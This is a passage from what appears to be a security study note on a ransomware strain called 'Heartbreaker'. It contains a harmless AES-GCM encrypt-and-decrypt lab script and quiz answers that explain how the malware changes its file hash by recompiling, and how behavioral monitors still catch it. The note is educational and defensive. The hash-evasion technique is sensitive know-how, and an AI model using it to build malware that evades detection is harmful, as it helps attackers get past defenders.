- **SaaS / Enterprise Apps:** Static file signatures or perimeter controls fail against novel malware variants just as rigid, signature-based Data Loss Prevention (DLP) rules fail against custom data exfiltration scripts running inside SaaS collaboration channels.

## 3. Safe Personal-Mac Lab (5–10 Min)
```bash
python3 -m venv /tmp/lab_venv
/tmp/lab_venv/bin/pip install -q cryptography
cat << 'EOF' > /tmp/lab_demo.py
import os
from pathlib import Path
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

# Simulate Heartbreaker-style AES-GCM encryption and decryption round-trip
key = AESGCM.generate_key(bit_length=128)
aesgcm = AESGCM(key)
nonce = os.urandom(12)

original_data = b"Confidential enterprise data belonging to user."
ciphertext = aesgcm.encrypt(nonce, original_data, None)

# Payload structure: nonce (12 bytes) + ciphertext/tag
payload = nonce + ciphertext

# Recovery phase using the hardcoded-style static key approach
extracted_nonce = payload[:12]
extracted_ciphertext = payload[12:]
recovered_data = aesgcm.decrypt(extracted_nonce, extracted_ciphertext, None)

print(f"Original: {original_data.decode()}")
print(f"Recovered: {recovered_data.decode()}")
assert original_data == recovered_data, "Decryption round-trip failed!"
print("Status: Success - AES-GCM decryption verified.")
EOF
/tmp/lab_venv/bin/python /tmp/lab_demo.py
rm -rf /tmp/lab_demo.py /tmp/lab_venv
```

## 4. Blind Recall Check
* **60-Second Look Back:**
1. Why does embedding source files via `include_str!` and recompiling locally allow a binary to alter its static hash without changing its runtime behavior? <details><summary>Reveal Answer</summary>Because the final machine code instructions compiled from the mutated source template execute identical logic (such as opening and encrypting files), even though the binary's byte sequence and cryptographic hash change.</details>
  2. How do behavior-based runtime monitors successfully intercept malware like Heartbreaker despite its use of metamorphic recompilation? <details><summary>Reveal Answer</summary>Behavioral engines focus on high-entropy file modifications and rapid write patterns against user directories rather than static binary file hashes, making the underlying mutation irrelevant to detection.</details>
* **Today's 2 Questions:**
  1. How does the inclusion of an authentication tag in AES-GCM prevent silent data corruption or invalid key usage during ransomware recovery attempts? <details><summary>Reveal Answer</summary>AES-GCM calculates an integrity tag alongside the ciphertext; if an incorrect decryption key is supplied or the payload is altered, the cipher verification explicitly fails with an exception rather than returning garbled or invalid plaintext.</details>
  2. Why does Heartbreaker's reliance on local Rust source compilation and execution limit its effectiveness as a real-world enterprise threat? <details><summary>Reveal Answer</summary>It depends on a heavy, noisy development toolchain (such as installing Cargo and compiling source code locally) which generates extensive disk activity and execution overhead, making it immediately conspicuous to system monitors.</details>

---
## 5. Verified Sources & Further Reading
- **Endpoint Security Framework** — [https://developer.apple.com/documentation/endpointsecurity.md](https://developer.apple.com/documentation/endpointsecurity)
- **AES-GCM** — [aes_gcm - Rust](https://docs.rs/aes-gcm/0.10.3/aarch64-apple-darwin/aes_gcm)
